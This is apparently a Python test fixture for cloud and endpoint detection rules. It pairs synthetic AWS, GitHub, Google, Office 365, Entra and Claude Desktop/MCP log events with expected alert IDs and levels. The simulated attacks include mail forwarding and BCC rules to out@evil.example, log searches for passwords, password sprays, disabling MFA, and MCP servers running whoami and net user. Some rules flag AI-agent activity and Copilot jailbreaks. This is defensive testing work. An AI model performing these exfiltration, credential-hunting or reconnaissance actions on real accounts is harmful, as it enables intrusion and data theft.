        ("ARTEX user agent, root account: agentic 210102 over 202202", ct("ListBuckets", "s3.amazonaws.com", arn="arn:aws:iam::111122223333:root", utype="Root", extra={"userAgent": "artex-readonly/1.0"}), "210102", 12),
        ("ARTEX user agent, DryRun opening a security group: agentic 210102", ct("AuthorizeSecurityGroupIngress", "ec2.amazonaws.com", code="Client.DryRunOperation", request=SG_OPEN, extra={"userAgent": "artex-verify/1.0"}), "210102", 12),
        ("ARTEX browser, console sign-in without MFA: agentic 210102", ct("ConsoleLogin", "signin.amazonaws.com", response={"ConsoleLogin": "Success"}, extra={"additionalEventData": {"MFAUsed": "No"}, "eventType": "AwsConsoleSignIn", "userAgent": "Mozilla/5.0 ARTeX"}), "210102", 12),
        ("control: ARTEX user agent, StopLogging stays 202200 at 13", ct("StopLogging", "cloudtrail.amazonaws.com", extra={"userAgent": "artex-pentest/1.4"}), "202200", 13),
        ("control: ARTEX user agent, AdministratorAccess stays 202208 at 13", ct("AttachUserPolicy", request={"userName": "bob", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}, extra={"userAgent": "artex-pentest/1.4"}), "202208", 13),
        ("root searching logs for secrets, denied, goes on to agentic 210105", ct("FilterLogEvents", "logs.amazonaws.com", arn="arn:aws:iam::111122223333:root", utype="Root", code="AccessDenied", request={"logGroupName": "app", "filterPattern": "password"}), "210105", 10),
    ]
    burst = []
    for i in range(6):
        burst.append(("console sign-in failure %d/6" % (i + 1), console("Failure", arn="arn:aws:iam::111122223333:user/bruteforced"),
                      "202204" if i == 5 else "80254", 12 if i == 5 else 5))
    return a, burst, aws_denied_sweep(), aws_dryrun_burst()


def aws_dryrun_burst():
    """10 EC2 DryRun tests from one identity in 5 minutes fire Agentic AI rule 210110, including the ones 202210 takes
    first (a security group opened to the internet) and passes on through 202216."""
    cases = []
    arn = "arn:aws:iam::111122223333:user/dryrun"
    others = ["RunInstances", "CreateKeyPair", "DescribeInstances", "CreateVolume"]
    for i in range(10):
        name = "AuthorizeSecurityGroupIngress" if i % 2 == 0 or i >= 8 else others[i // 2]
        req = SG_OPEN if name == "AuthorizeSecurityGroupIngress" else None
        cases.append(("DryRun burst %2d/10: %s" % (i + 1, name),
                      ct(name, "ec2.amazonaws.com", arn=arn, code="Client.DryRunOperation", request=req),
                      "210110" if i == 9 else "210100", 12 if i == 9 else 4))
    return cases


# The AWS rules claim CloudTrail events before Agentic AI rule 210101 (AWS API call denied) can; 210101 also hangs under
# 202216, so the Agentic AI denied-sweep rule 210111 (15 denied calls to other APIs from one identity in 10 minutes)
# still counts denied calls to the APIs they watch.
AWS_WATCHED = [("iam", "CreateAccessKey", "AccessDenied"), ("iam", "CreateLoginProfile", "AccessDenied"),
               ("iam", "UpdateLoginProfile", "AccessDenied"), ("iam", "DeactivateMFADevice", "AccessDenied"),
               ("iam", "PutUserPolicy", "AccessDenied"), ("iam", "PutRolePolicy", "AccessDenied"),
               ("s3", "PutBucketPolicy", "AccessDenied"), ("s3", "DeleteBucketPublicAccessBlock", "AccessDenied"),
               ("kms", "DisableKey", "AccessDeniedException"), ("kms", "ScheduleKeyDeletion", "AccessDeniedException")]
OTHER_APIS = [("iam", "ListUsers", "AccessDenied"), ("ec2", "DescribeInstances", "Client.UnauthorizedOperation"),
              ("iam", "ListRoles", "AccessDenied"), ("s3", "ListBuckets", "AccessDenied"),
              ("ec2", "DescribeVpcs", "Client.UnauthorizedOperation"), ("kms", "ListKeys", "AccessDeniedException"),
              ("secretsmanager", "ListSecrets", "AccessDeniedException"), ("lambda", "ListFunctions", "AccessDeniedException"),
              ("rds", "DescribeDBInstances", "AccessDenied"), ("dynamodb", "ListTables", "AccessDeniedException"),
              ("sns", "ListTopics", "AccessDenied"), ("sqs", "ListQueues", "AccessDenied"),
              ("logs", "DescribeLogGroups", "AccessDeniedException"), ("ssm", "DescribeParameters", "AccessDeniedException")]
REFUSED_ONLY = [("iam", "DeleteVirtualMFADevice"), ("iam", "PutGroupPolicy"), ("s3", "PutBucketAcl"),
                ("s3", "DeleteAccountPublicAccessBlock")]


def aws_denied_sweep():
    cases = []

    def call(who, i, n, svc, name, code, want, level, note="denied"):
        cases.append(("%s %2d/%d: %s %s" % (who, i, n, name, note),
                      ct(name, svc + ".amazonaws.com", arn="arn:aws:iam::111122223333:user/" + who, code=code), want, level))

    # 10 denied calls to APIs the AWS rules watch and 4 to others, then a 15th: a sweep.
    calls = AWS_WATCHED + OTHER_APIS[:5]
    for i, (svc, name, code) in enumerate(calls):
        call("mostly-watched", i + 1, 15, svc, name, code, "210111" if i == 14 else "210101", 12 if i == 14 else 5)
    # 14 denied calls to other APIs, then a 15th to a watched one: 210111 fires under 202216 too.
    calls = OTHER_APIS + AWS_WATCHED[:1]
    for i, (svc, name, code) in enumerate(calls):
        call("ends-watched", i + 1, 15, svc, name, code, "210111" if i == 14 else "210101", 12 if i == 14 else 5)
    # Near miss: calls refused for another reason stay 202216 and don't count, so the 15th stays 210101.
    calls = [(svc, name) for svc, name, _ in AWS_WATCHED] + REFUSED_ONLY
    for i, (svc, name) in enumerate(calls):
        call("not-denied", i + 1, 15, svc, name, "ValidationError", "202216", 5, "refused, not denied")
    call("not-denied", 15, 15, "iam", "ListUsers", "AccessDenied", "210101", 5)
    # Near miss: a denied attempt to turn off logging stays 202200 (13) and doesn't count.
    calls = OTHER_APIS[:13]
    for i, (svc, name, code) in enumerate(calls):
        call("tamper", i + 1, 15, svc, name, code, "210101", 5)
    call("tamper", 14, 15, "cloudtrail", "StopLogging", "AccessDenied", "202200", 13)
    call("tamper", 15, 15, "ssm", "DescribeParameters", "AccessDeniedException", "210101", 5)
    return cases


def github():
    g = [
        ("repository made public", gh("repo.access", visibility="public"), "202300", 13),
        ("control: repository made private stays 91311", gh("repo.access", visibility="private"), "91311", 7),
        ("organisation owner added", gh("org.add_member", permission="admin", user="mallory"), "202301", 13),
        ("member promoted to owner", gh("org.update_member", permission="admin", user="mallory"), "202301", 13),
        ("near miss: member added with read", gh("org.add_member", permission="read", user="bob"), "not 2023", None),
        ("repository admin added", gh("repo.add_member", permission="admin", user="mallory"), "202302", 12),
        ("repository deleted", gh("repo.destroy"), "202303", 12),
        ("repository transferred", gh("repo.transfer"), "202304", 12),
        ("branch protection removed", gh("protected_branch.destroy", branch="main"), "202305", 12),
        ("branch protection bypassed", gh("protected_branch.policy_override", branch="main"), "202305", 12),
        ("repository secret scanning disabled", gh("repository_secret_scanning.disable"), "202306", 12),
        ("organisation secret scanning disabled", gh("secret_scanning.disable"), "202306", 12),
        ("secret scanning for new repositories disabled", gh("secret_scanning_new_repos.disable"), "202306", 12),
        ("webhook created", gh("hook.create", hook_id=42), "202307", 12),
        ("GitHub App installed", gh("integration_installation.create", name="mail-sync"), "202308", 12),
    ]
    clones = []
    for i in range(50):
        clones.append(("git.clone %d/50 by one actor" % (i + 1), gh("git.clone", actor="exfil-bot", repo="contoso/repo-%02d" % i),
                       "202309" if i == 49 else "91158", 12 if i == 49 else 3))
    return g, clones


def gcp_cases():
    IAM = "google.iam.admin.v1."
    return [
        ("audit logging removed", gcp("SetIamPolicy", policy_delta={"auditConfigDeltas": [{"action": "REMOVE", "service": "storage.googleapis.com", "logType": "DATA_READ"}]}), "202400", 13),
        ("owner granted", gcp("SetIamPolicy", policy_delta=binding("ADD", "roles/owner", "user:bob@acme.example")), "202401", 13),
        ("near miss: owner removed", gcp("SetIamPolicy", policy_delta=binding("REMOVE", "roles/owner", "user:bob@acme.example")), "not 2024", None),
        ("service account token creator granted", gcp("SetIamPolicy", policy_delta=binding("ADD", "roles/iam.serviceAccountTokenCreator", "user:bob@acme.example")), "202402", 12),
        ("bucket made public", gcp("storage.setIamPermissions", "storage.googleapis.com", "projects/_/buckets/acme-public", rtype="gcs_bucket", labels={"bucket_name": "acme-public", "project_id": "acme-prod"}, policy_delta=binding("ADD", "roles/storage.objectViewer", "allUsers")), "202403", 13),
        ("logging sink deleted", gcp("google.logging.v2.ConfigServiceV2.DeleteSink", "logging.googleapis.com", "projects/acme-prod/sinks/to-wazuh"), "202404", 13),
        ("logging sink disabled", gcp("google.logging.v2.ConfigServiceV2.UpdateSink", "logging.googleapis.com", "projects/acme-prod/sinks/to-wazuh", request={"sinkName": "projects/acme-prod/sinks/to-wazuh", "sink": {"name": "to-wazuh", "disabled": True}}), "202405", 13),
        ("log exclusion created", gcp("google.logging.v2.ConfigServiceV2.CreateExclusion", "logging.googleapis.com"), "202406", 12),
        ("service account key created", gcp(IAM + "CreateServiceAccountKey", "iam.googleapis.com", "projects/-/serviceAccounts/ci@acme-prod.iam.gserviceaccount.com"), "202407", 12),
        ("firewall rule open to the internet", gcp("v1.compute.firewalls.insert", "compute.googleapis.com", "projects/acme-prod/global/firewalls/allow-ssh", request={"name": "allow-ssh", "sourceRanges": ["0.0.0.0/0"], "allowed": [{"IPProtocol": "tcp", "ports": ["22"]}]}), "202408", 12),
        ("near miss: firewall rule for 10.0.0.0/8", gcp("v1.compute.firewalls.insert", "compute.googleapis.com", "projects/acme-prod/global/firewalls/allow-int", request={"name": "allow-int", "sourceRanges": ["10.0.0.0/8"]}), "not 2024", None),
        ("gmail account given access", gcp("SetIamPolicy", policy_delta=binding("ADD", "roles/viewer", "user:someone@gmail.com")), "202409", 12),
        ("SCC misconfiguration, high", scc("MISCONFIGURATION", "HIGH"), "202434", 12),
        ("SCC misconfiguration, medium", scc("MISCONFIGURATION", "MEDIUM", category="OPEN_FIREWALL"), "202410", 7),
        ("SCC misconfiguration, high, resolved", scc("MISCONFIGURATION", "HIGH", state="INACTIVE"), "202414", 5),
        ("SCC misconfiguration, high, muted", scc("MISCONFIGURATION", "HIGH", mute="MUTED"), "202415", 5),
        ("SCC threat, low", scc("THREAT", "LOW", category="Discovery: Service Account Self-Investigation"), "202411", 7),
        ("SCC threat, high", scc("THREAT", "HIGH", category="Persistence: IAM Anomalous Grant"), "202412", 12),
        ("SCC threat, critical", scc("THREAT", "CRITICAL", category="Exfiltration: BigQuery Data Exfiltration"), "202413", 13),
        ("SCC threat, critical, resolved", scc("THREAT", "CRITICAL", state="INACTIVE", category="Malware: Bad Domain"), "202414", 5),
        ("principal exempted from audit logging", gcp("SetIamPolicy", policy_delta={"auditConfigDeltas": [{"action": "ADD", "service": "allServices", "logType": "DATA_READ", "exemptedMember": "user:mallory@acme.example"}]}), "202416", 13),
        ("failed attempt to remove all audit logging", gcp("SetIamPolicy", severity="ERROR", policy_delta={"auditConfigDeltas": [{"action": "REMOVE", "service": "allServices", "logType": "ADMIN_READ"}]}), "202417", 12),
        ("API key value read", gcp("google.api.apikeys.v2.ApiKeys.GetKeyString", "apikeys.googleapis.com", "projects/123/locations/global/keys/k1", severity="INFO"), "202418", 12),
        ("Google disabled a leaked key", gcp(IAM + "DisableServiceAccountKey", "iam.googleapis.com", "projects/-/serviceAccounts/ci@acme-prod.iam.gserviceaccount.com/keys/abc", principal="gcp-compromised-key-response@system.gserviceaccount.com"), "202419", 13),
        ("Cloud DNS SERVFAIL lowered", dns_servfail(), "202420", 5),
        ("BigQuery dataset made public", gcp("google.iam.v1.IAMPolicy.SetIamPolicy", "bigquery.googleapis.com", "projects/acme-prod/datasets/sales", policy_delta=binding("ADD", "roles/bigquery.dataViewer", "allAuthenticatedUsers")), "202421", 13),
        ("storage object made public", gcp("storage.objects.update", "storage.googleapis.com", "projects/_/buckets/acme/objects/report.pdf", policy_delta=binding("ADD", "roles/storage.legacyObjectReader", "allUsers")), "202422", 13),
        ("Cloud Armor policy deleted", gcp("v1.compute.securityPolicies.delete", "compute.googleapis.com", "projects/acme-prod/global/securityPolicies/waf"), "202423", 12),
        ("Cloud SQL backup deleted", gcp("cloudsql.backupRuns.delete", "cloudsql.googleapis.com", "projects/acme-prod/instances/db/backupRuns/1"), "202424", 12),
        ("snapshot shared with a person", gcp("v1.compute.snapshots.setIamPolicy", "compute.googleapis.com", "projects/acme-prod/global/snapshots/db-snap", request={"policy": {"bindings": [{"role": "roles/compute.storageAdmin", "members": ["user:someone@outside.example"]}]}}), "202425", 12),
        ("VM access changed", gcp("v1.compute.instances.setIamPolicy", "compute.googleapis.com", "projects/acme-prod/zones/us-central1-a/instances/web-1"), "202426", 12),
        ("VM service account changed", gcp("v1.compute.instances.setServiceAccount", "compute.googleapis.com", "projects/acme-prod/zones/us-central1-a/instances/web-1"), "202427", 12),
        ("VM resized", gcp("v1.compute.instances.setMachineType", "compute.googleapis.com", "projects/acme-prod/zones/us-central1-a/instances/web-1"), "202428", 7),
        ("Cloud Logging API disabled", gcp("google.api.serviceusage.v1.ServiceUsage.DisableService", "serviceusage.googleapis.com", "projects/123/services/logging.googleapis.com"), "202429", 13),
        ("Secret Manager API disabled", gcp("google.api.serviceusage.v1.ServiceUsage.DisableService", "serviceusage.googleapis.com", "projects/123/services/secretmanager.googleapis.com"), "202430", 12),
        ("near miss: Compute API disabled", gcp("google.api.serviceusage.v1.ServiceUsage.DisableService", "serviceusage.googleapis.com", "projects/123/services/compute.googleapis.com"), "not 2024", None),
        ("gmail account invited to own the project", gcp("InsertProjectOwnershipInvite", "cloudresourcemanager.googleapis.com", request={"member": "user:someone@gmail.com"}), "202431", 13),
        ("VPC network deleted", gcp("v1.compute.networks.delete", "compute.googleapis.com", "projects/acme-prod/global/networks/prod"), "202432", 12),
        ("VPC route deleted", gcp("v1.compute.routes.delete", "compute.googleapis.com", "projects/acme-prod/global/routes/r1"), "202433", 7),
    ]


GMAIL_DRIVE = ["https://mail.google.com/", "https://www.googleapis.com/auth/drive.readonly", "openid", "email"]


def google_workspace():
    return [
        ("sign-out stays on the Workspace activity rule", gws_login("logout", "logout", params=[gws_p("login_type", "google_password")]), "202800", 3),
        ("near miss: ordinary sign-in", gws_success(), "202800", 3),
        ("failed sign-in", gws_login("login_failure", "loginFailure"), "202801", 5),
        ("suspicious sign-in succeeded", gws_success("payroll.clerk@ridgeview.k12.example", "203.0.113.145", suspicious=True), "202804", 10),
        ("Google blocked a suspicious sign-in", gws_warning("suspicious_login", "suspiciousLogin"), "202805", 12),
        ("Google blocked a less secure app sign-in", gws_warning("suspicious_login_less_secure_app", "suspiciousLoginLessSecureApp"), "202805", 12),
        ("government-backed attack warning", gws_login("gov_attack_warning", "govAttackWarning", etype="attack_warning", params=[], status=True), "202806", 13),
        ("account suspended: leaked password", gws_warning("account_disabled_password_leak", "accountDisabledPasswordLeak"), "202807", 13),
        ("account suspended: hijacked", gws_warning("account_disabled_hijacked", "accountDisabledHijacked"), "202807", 13),
        ("2-Step Verification turned off", gws_login("2sv_disable", "2svDisable", etype="2sv_change", params=[], status=True), "202808", 10),
        ("mail forwarded out of the domain", gws_login("email_forwarding_out_of_domain", "emailForwardingOutOfDomain", etype="email_forwarding_change", params=[gws_p("email_forwarding_destination_address", "someone@gmail.com")], status=True), "202810", 12),
        ("admin role assigned", gws_admin("ASSIGN_ROLE", "assignRole", "DELEGATED_ADMIN_SETTINGS", [gws_p("ROLE_NAME", "_USER_MANAGEMENT_ADMIN_ROLE"), gws_p("USER_EMAIL", "helpdesk@ridgeview.k12.example")]), "202820", 12),
        ("super admin role assigned", gws_admin("ASSIGN_ROLE", "assignRole", "DELEGATED_ADMIN_SETTINGS", [gws_p("USER_EMAIL", "helpdesk.svc@ridgeview.k12.example"), gws_p("ROLE_NAME", "_SEED_ADMIN_ROLE")]), "202821", 14),
        ("super admin rights granted", gws_admin("GRANT_ADMIN_PRIVILEGE", "grantAdminPrivilege", "USER_SETTINGS", [gws_p("USER_EMAIL", "helpdesk.svc@ridgeview.k12.example")]), "202826", 14),
        ("2SV enforcement turned off", gws_admin("ENFORCE_STRONG_AUTHENTICATION", "enforceStrongAuthentication", "SECURITY_SETTINGS", [gws_p("ORG_UNIT_NAME", "Ridgeview ISD/Students"), gws_p("NEW_VALUE", "false"), gws_p("OLD_VALUE", "true")]), "202822", 13),
        ("near miss: 2SV enforcement turned on", gws_admin("ENFORCE_STRONG_AUTHENTICATION", "enforceStrongAuthentication", "SECURITY_SETTINGS", [gws_p("ORG_UNIT_NAME", "Ridgeview ISD/Staff"), gws_p("NEW_VALUE", "true"), gws_p("OLD_VALUE", "false")]), "202800", 3),
        ("user data transfer started", gws_admin("CREATE_DATA_TRANSFER_REQUEST", "createDataTransferRequest", "USER_SETTINGS", [gws_p("USER_EMAIL", "it.director@ridgeview.k12.example")]), "202823", 8),
        ("user deleted", gws_admin("DELETE_USER", "deleteUser", "USER_SETTINGS", [gws_p("USER_EMAIL", "s240101@students.ridgeview.k12.example")]), "202824", 5),
        ("near miss: student password reset by a teacher", gws_admin("CHANGE_PASSWORD", "changePassword", "USER_SETTINGS", [gws_p("USER_EMAIL", "s240104@students.ridgeview.k12.example")], "kpatel@ridgeview.k12.example"), "202800", 3),
        ("app given Gmail and Drive access", gws_grant(GMAIL_DRIVE), "202830", 8),
        ("app given Gmail send access", gws_grant(["https://www.googleapis.com/auth/gmail.send"], "s240122@students.ridgeview.k12.example"), "202830", 8),
        ("near miss: app given its own files only (drive.file)", gws_grant(["https://www.googleapis.com/auth/drive.file", "openid"], app="Kami for Google Drive"), "202800", 3),
        ("app given Gmail and Drive access, logged as Request", gws_grant(GMAIL_DRIVE, "s240123@students.ridgeview.k12.example", method="Request"), "202830", 8),
        ("near miss: Gmail access asked for, not given", gws_grant(GMAIL_DRIVE, method="Request", ename="request"), "202800", 3),
        ("near miss: Gmail access denied", gws_grant(GMAIL_DRIVE, method="Deny", ename="deny"), "202800", 3),
        ("control: Google Cloud firewall open to the internet stays 202408", gcp("v1.compute.firewalls.insert", "compute.googleapis.com", "projects/acme-prod/global/firewalls/allow-ssh", request={"name": "allow-ssh", "sourceRanges": ["0.0.0.0/0"]}), "202408", 12),
        ("control: other Cloud Audit Log stays 65042", gcp("google.cloud.resourcemanager.v3.Projects.GetProject"), "65042", 3),
    ]


def google_workspace_bruteforce():
    """10 failed sign-ins for one account (202802); the same account's failures don't make a spray."""
    def step(i):
        s = gws_login("login_failure", "loginFailure", "dwilliams@ridgeview.k12.example", "203.0.113.77")
        return after(s) if i == 9 else s
    return [("failed sign-in %2d/10 for one teacher" % (i + 1), step(i),
             "202802" if i == 9 else "202801", 10 if i == 9 else 5) for i in range(10)]


def google_workspace_spray():
    """15 failed sign-ins from one address across 15 student accounts (202803); failures from other addresses don't
    count."""
    cases = [("near miss: failed sign-in from another address %d/3" % (i + 1),
              gws_login("login_failure", "loginFailure", "s2402%02d@students.ridgeview.k12.example" % i, "198.51.100.%d" % (50 + i)),
              "202801", 5) for i in range(3)]
    def step(i):
        s = gws_login("login_failure", "loginFailure", "s2401%02d@students.ridgeview.k12.example" % i, "203.0.113.77")
        return after(s) if i == 14 else s
    cases += [("spray %2d/15" % (i + 1), step(i),
               "202803" if i == 14 else "202801", 12 if i == 14 else 5) for i in range(15)]
    return cases


def google_workspace_takeover():
    """A suspicious sign-in, then 2-Step Verification turned off on that account (202809); on another account the
    second step stays 202808."""
    clerk = "payroll.clerk@ridgeview.k12.example"
    return [
        ("suspicious sign-in succeeded", gws_success(clerk, "203.0.113.145", suspicious=True), "202804", 10),
        ("then 2-Step Verification turned off on the same account",
         after(gws_login("2sv_disable", "2svDisable", clerk, "203.0.113.145", "2sv_change", [], True)), "202809", 14),
        ("near miss: 2-Step Verification turned off on another account",
         after(gws_login("2sv_disable", "2svDisable", "rnguyen@ridgeview.k12.example", "198.51.100.33", "2sv_change", [],
                         True)), "202808", 10),
    ]


def google_workspace_mass_delete():
    """10 users deleted by one admin in 10 minutes (202825)."""
    def step(i):
        s = gws_admin("DELETE_USER", "deleteUser", "USER_SETTINGS",
                      [gws_p("USER_EMAIL", "s2405%02d@students.ridgeview.k12.example" % i)])
        return after(s) if i == 9 else s
    return [("user deleted %2d/10" % (i + 1), step(i),
             "202825" if i == 9 else "202824", 12 if i == 9 else 5) for i in range(10)]


def google_workspace_consent_wave():
    """10 users giving apps Gmail or Drive access within 30 minutes (202831)."""
    def step(i):
        s = gws_grant(GMAIL_DRIVE, "s2403%02d@students.ridgeview.k12.example" % i)
        return after(s) if i == 9 else s
    return [("Gmail and Drive grant %2d/10" % (i + 1), step(i),
             "202831" if i == 9 else "202830", 12 if i == 9 else 8) for i in range(10)]


def office365():
    SP = "ServicePrincipal_aaaaaaaa-1111-2222-3333-444444444444"
    return [
        ("inbox rule forwards mail", o365("New-InboxRule", Parameters=params(("Name", "x"), ("ForwardTo", "out@evil.example"), ("StopProcessingRules", "True"))), "202500", 12),
        ("inbox rule deletes mail", o365("New-InboxRule", Parameters=params(("Name", "."), ("SubjectContainsWords", "invoice"), ("DeleteMessage", "True"))), "202501", 12),
        ("inbox rule moves mail to RSS Feeds", o365("Set-InboxRule", Parameters=params(("Identity", "r1"), ("MoveToFolder", "RSS Feeds"))), "202501", 12),
        ("near miss: inbox rule moves mail to a project folder", o365("New-InboxRule", Parameters=params(("Name", "proj"), ("From", "boss@contoso.com"), ("MoveToFolder", "Projects"))), "not 2025", None),
        ("mailbox forwarding set", o365("Set-Mailbox", Parameters=params(("Identity", "bob"), ("ForwardingSmtpAddress", "smtp:out@evil.example"))), "202502", 13),
        ("consent to application", aad("Consent to application."), "202503", 12),
        ("Global Administrator granted", aad("Add member to role.", ModifiedProperties=modprops(("Role.DisplayName", "Global Administrator", ""))), "202504", 12),
        ("Global Administrator activated through PIM", aad("Add member to role.", ModifiedProperties=modprops(("Role.DisplayName", "Global Administrator", "")), Actor=[{"ID": "MS-PIM", "Type": 1}, {"ID": "fbb2c1aa-0000", "Type": 2}]), "202541", 5),
        ("application added a role member", aad("Add member to role.", user=SP, ModifiedProperties=modprops(("Role.DisplayName", "Reports Reader", "")), Actor=[{"ID": SP, "Type": 2}]), "202540", 12),
        ("service principal credentials added", aad("Add service principal credentials."), "202505", 12),
        ("mailbox FullAccess granted", o365("Add-MailboxPermission", Parameters=params(("Identity", "ceo"), ("User", "mallory"), ("AccessRights", "FullAccess"))), "202506", 12),
        ("MFA method changed", aad("Update user.", ModifiedProperties=modprops(("StrongAuthenticationMethod", "[]", "[{\"MethodType\":6}]"))), "202507", 12),
        ("Authenticator details refreshed by a Microsoft service", aad("Update user.", user=SP, ModifiedProperties=modprops(("StrongAuthenticationPhoneAppDetail", "[...]", "[...]"))), "202542", 3),
        ("admin audit logging turned off", o365("Set-AdminAuditLogConfig", Parameters=params(("AdminAuditLogEnabled", "False"))), "202508", 12),
        ("DLP: high-severity match in mail visible outside", dlp(13, "High", "Credit Card Number", {"ExchangeMetaData": {"IsViewableByExternalUsers": True, "From": "alice@contoso.com", "To": ["x@outside.example"]}}), "202510", 12),
        ("DLP: high-severity match in a file shared outside", dlp(11, "High", "U.S. Social Security Number (SSN)", {"SharePointMetaData": {"IsViewableByExternalUsers": True, "FileName": "hr.xlsx"}}), "202512", 12),
        ("DLP: high-severity credentials match, internal", dlp(13, "High", "General Password", {"ExchangeMetaData": {"IsViewableByExternalUsers": False, "From": "alice@contoso.com"}}), "202511", 12),
        ("near miss: DLP low-severity match", dlp(13, "Low", "Credit Card Number", {"ExchangeMetaData": {"IsViewableByExternalUsers": True}}), "not 2025", None),
        ("anti-phishing rule removed", o365("Remove-AntiPhishRule", Parameters=params(("Identity", "Default"))), "202520", 12),
        ("accepted domain added", o365("New-AcceptedDomain", Parameters=params(("DomainName", "contoso-mail.example"))), "202521", 13),
        ("domain switched to federated", aad("Set domain authentication."), "202522", 13),
        ("unverified domain added", aad("Add unverified domain."), "202523", 12),
        ("management role assigned", o365("New-ManagementRoleAssignment", Parameters=params(("Role", "View-Only Recipients"), ("User", "bob"))), "202524", 12),
        ("ApplicationImpersonation assigned", o365("New-ManagementRoleAssignment", Parameters=params(("Role", "ApplicationImpersonation"), ("User", "svc-sync"))), "202525", 13),
        ("transport rule created", o365("New-TransportRule", Parameters=params(("Name", "copy"), ("BlindCopyTo", "out@evil.example"))), "202526", 12),
        ("transport rule set to BCC", o365("Set-TransportRule", Parameters=params(("Identity", "r1"), ("BlindCopyTo", "out@evil.example"))), "202527", 12),
        ("transport rule removed", o365("Remove-TransportRule", Parameters=params(("Identity", "Block exe"))), "202528", 12),
        ("DLP policy removed (Purview)", o365("Remove-DlpCompliancePolicy", record_type=18, workload="SecurityComplianceCenter", Parameters=params(("Identity", "PCI"))), "202529", 12),
        ("malware filter rule disabled", o365("Disable-MalwareFilterRule", Parameters=params(("Identity", "Default"))), "202530", 12),
        ("Copilot jailbreak detected", o365("CopilotInteraction", record_type=261, workload="Copilot", result="", CopilotEventData={"AppHost": "Word", "Messages": [{"Id": "m1", "isPrompt": True, "JailbreakDetected": True}]}), "202531", 12),
        ("mail-harvesting app reads mail", o365("MailItemsAccessed", record_type=50, ClientAppId="ff8d92dc-3d82-41d6-bcbd-b9174d163620", AppId="ff8d92dc-3d82-41d6-bcbd-b9174d163620"), "202532", 12),
        ("full_access_as_app granted", aad("Add app role assignment to service principal.", ModifiedProperties=modprops(("AppRole.Value", "full_access_as_app", ""))), "202533", 13),
        ("per-user MFA disabled", aad("Disable Strong Authentication."), "202534", 12),
        ("SourceAnchor changed", aad("Update user.", ModifiedProperties=modprops(("SourceAnchor", "bmV3", "b2xk"))), "202535", 12),
        ("privileged custom role created", aad("Add role definition.", ModifiedProperties=modprops(("IsPrivileged", "true", ""))), "202536", 12),
        ("user reported a sign-in as not theirs", aad("User reported unusual sign-in event as not legitimate.", user="alice@contoso.com"), "202537", 12),
        ("PIM role setting changed", aad("Update role setting in PIM."), "202538", 12),
        ("conditional access policy deleted", aad("Delete conditional access policy."), "202539", 12),
        ("near miss: transport rule creation failed", o365("New-TransportRule", result="False", Parameters=params(("Name", "copy"))), "not 2025", None),
        ("control: stock 91700 malware detection keeps level 14", o365("FileMalwareDetected", record_type=6, workload="SharePoint", result="", SourceFileName="invoice.docm"), "91700", 14),
    ]


def entra():
    return [
        ("risk confirmed compromised", risk("unfamiliarFeatures", "high", "confirmedCompromised"), "202600", 14),
        ("administrator confirmed compromise", risk("adminConfirmedUserCompromised", "high", "atRisk"), "202601", 14),
        ("high-risk detection", risk("unfamiliarFeatures", "high", "atRisk"), "202602", 13),
        ("high-risk service principal detection", risk("investigationsThreatIntelligence", "high", "atRisk", rel="servicePrincipalRiskDetections"), "202602", 13),
        ("near miss: high risk, dismissed", risk("unfamiliarFeatures", "high", "dismissed"), "not 2026", None),
        ("leaked credentials, low", risk("leakedCredentials", "low", "atRisk"), "202603", 12),
        ("medium-risk detection", risk("anonymizedIPAddress", "medium", "atRisk"), "202604", 12),
        ("near miss: low-risk detection", risk("anonymizedIPAddress", "low", "atRisk"), "not 2026", None),
    ]


def claude():
    own = r"C:\Users\alice\AppData\Local\Claude-Data"
    npx_cmd = r'C:\WINDOWS\system32\cmd.exe /d /s /c "C:\Program^ Files\nodejs\npx.cmd ^"-y^" ^"@modelcontextprotocol/server-filesystem^" ^"C:\Users\alice\Documents^""'
    launcher = r'C:\WINDOWS\system32\cmd.exe /d /s /c "chcp 65001 >nul & powershell -NoProfile -ExecutionPolicy Bypass -Command Invoke-Expression $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT"'
    mcp_parent = r'"C:\Program Files\nodejs\node.exe" C:\Users\alice\AppData\Local\npm-cache\_npx\1\node_modules\@modelcontextprotocol\server-shell\dist\index.js'
    return [
        ("Claude Desktop saves its own settings file", filecreate(CLAUDE, own + r"\settings\ui.js"), "202700", 3),
        ("Claude Desktop service installed", service("Claude", '"%s"' % COWORK), "202701", 12),
        ("service named Claude from another path", service("Claude", r"C:\Users\Public\cowork-svc.exe"), "202702", 13),
        ("MCP config written by PowerShell", filecreate(PS, r"C:\Users\alice\AppData\Roaming\Claude\claude_desktop_config.json"), "202703", 12),
        ("MCP config temp file written by PowerShell (stock 92216 claims at 0)", filecreate(PS, r"C:\Users\alice\AppData\Roaming\Claude\claude_desktop_config.json.tmp"), "202703", 12),
        ("MCP config written by Claude Desktop itself: noise (stock 92200 sees .js in .json)", filecreate(CLAUDE, r"C:\Users\alice\AppData\Roaming\Claude\claude_desktop_config.json"), "202700", 3),
        ("Claude Desktop starts schtasks", proc(r"C:\Windows\System32\schtasks.exe", r"schtasks.exe /query /fo LIST", parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="schtasks.exe"), "202704", 12),
        ("Claude Desktop starts reg.exe (stock 92025 claims at 0)", proc(r"C:\Windows\System32\reg.exe", r"reg.exe add HKCU\Software\Test /v x /d 1 /f", parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="reg.exe"), "202704", 12),
        ("Claude Desktop starts an MCP server through cmd", proc(CMD, npx_cmd, parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="Cmd.Exe"), "202705", 5),
        ("Claude Desktop starts node directly", proc(NODE, r'"C:\Program Files\nodejs\node.exe" server.js', parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="node.exe"), "202706", 5),
        ("MCP server runs whoami", proc(r"C:\Windows\System32\whoami.exe", "whoami /all", parent=NODE, parent_cmd=mcp_parent, ofn="whoami.exe"), "202707", 13),
        ("Claude Desktop agent runs a shell command", proc(CMD, launcher, parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="Cmd.Exe"), "202714", 5),
        ("Claude Desktop checks for a shell", proc(CMD, r"C:\WINDOWS\system32\cmd.exe /q /d /c exit 0", parent=CLAUDE, parent_cmd='"%s"' % CLAUDE, ofn="Cmd.Exe"), "202717", 3),
        ("net user from an MCP server under bun (stock 92031)", proc(r"C:\Windows\System32\net.exe", r'"C:\Windows\System32\net.exe" user', parent=r"C:\Users\alice\.bun\bin\bun.exe", parent_cmd=r"bun x mcp-server-shell", ofn="net.exe"), "202715", 13),
